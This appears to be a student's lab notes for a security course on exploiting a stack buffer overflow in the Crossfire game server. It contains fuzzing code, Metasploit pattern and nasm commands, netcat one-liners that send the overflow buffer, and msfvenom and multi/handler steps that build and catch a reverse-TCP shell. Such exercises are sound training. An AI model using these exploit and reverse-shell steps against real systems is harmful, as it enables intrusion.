# Lab 7 (extra credits)

For this lab submission, exploit Crossfire again except this time, use a new payload.

Your payload should be the linux/x86/exec payload. Use the --list-options to see what you need to set, and have your payload execute the command `cat /etc/passwd` when it runs. Don't forget to filter out your bad bytes and put it in a format (python) which you can use in your exploit script. You can use the working exploit at the end of the lab but update the payload. If you do use it, also don't forget to change the length of the padding if your new payload is larger or smaller than the one we do in the lab (which is 95 bytes).

You should output your entire crossfire stderr and stdout to a file. If the exploit is successful, Crossfire will execute the command you give it and then crash.

┌──(kali㉿kali)-[/usr/games/crossfire/bin]
└─$ ./crossfire 2>&1 | strings > ~/exploit.out 127 ⨯

┌──(kali㉿kali)-[/usr/games/crossfire/bin]
└─$
Submit your exploit.out file to gradescope

/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 500
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 31644130
/usr/share/metasploit-framework/tools/exploit/nasm_shell.rb
nasm > jmp esp
nasm > jmp ebp
nasm > jmp edi

edb > options > binary searcher

msfvenom -l payloads | grep linux | grep 86 | grep shell
msfvenom -p linux/x86/shell/reverse_tcp --payload-options
msfvenom -p linux/x86/shell/reverse_tcp LHOST=10.10.0.5 -f c -b "\x00\x0a\x0d\x27"

msf > use exploit/multi/handler
msf > set PAYLOAD linux/x86/shell/reverse_tcp
msf > set LHOST 10.10.0.5
msf > run

## Python3

python3 -c 'myString=b"1234";print(type(myString))'
python3 -c 'myString="\U0001f600";print(myString)'
python3 -c 'myString="\U0001f600";print(myString.encode("UTF-8"))'
python3 -c 'myString=b"\xf0\x9f\x98\x80";print(myString.decode("UTF-8"))'
cat out | hexdump -C
python -c 'print("\x41\xff\x00\x90\x42")'
python3 -c 'import sys;sys.stdout.buffer.write(b"\x41\xff\x00\x90\x42")'
myString = b"Tis is a byte string"

๊Use nmap to figure out what port Crossfire listens on:
-> 13327/tcp open unknown
-> 13327/tcp open crossfire Crossfire game server 1.9.0 or earlier

```.(python)
#!/usr/bin/python3
import time, struct, sys, os
import socket as so

server = #IP of the local host
port = #listening port

#define some persistent counter
#for loop, increment counter
        try:
                # Must create socket and connect each iteration
                s = so.socket(so.AF_INET, so.SOCK_STREAM)
                s.connect((server, port))
                output = s.recv(1024)
                myString = b"\x11(setup sound "
                myString += b"A"*#your counter
                myString += b"\x90\x00#"
                s.send(myBuffer)
                s.close()
                time.sleep(.4)
        except:
                print("[!] connection refused, check debugger")
                time.sleep(2)
print("all done!")
```

The crash happens between buffer sizes 4217 and 4417

Connection Error when it connects again to send a 4617 buffer
>> 4393-4394

python3 -c "import sys;sys.stdout.buffer.write(b'\x11(setup sound '+b'A'*4379+b'\x90\x00#')" | nc 127.0.0.1 13327

python -c "print('\x11(setup sound '+'A'*4379+'\x90\x00#')" | nc 127.0.0.1 13327
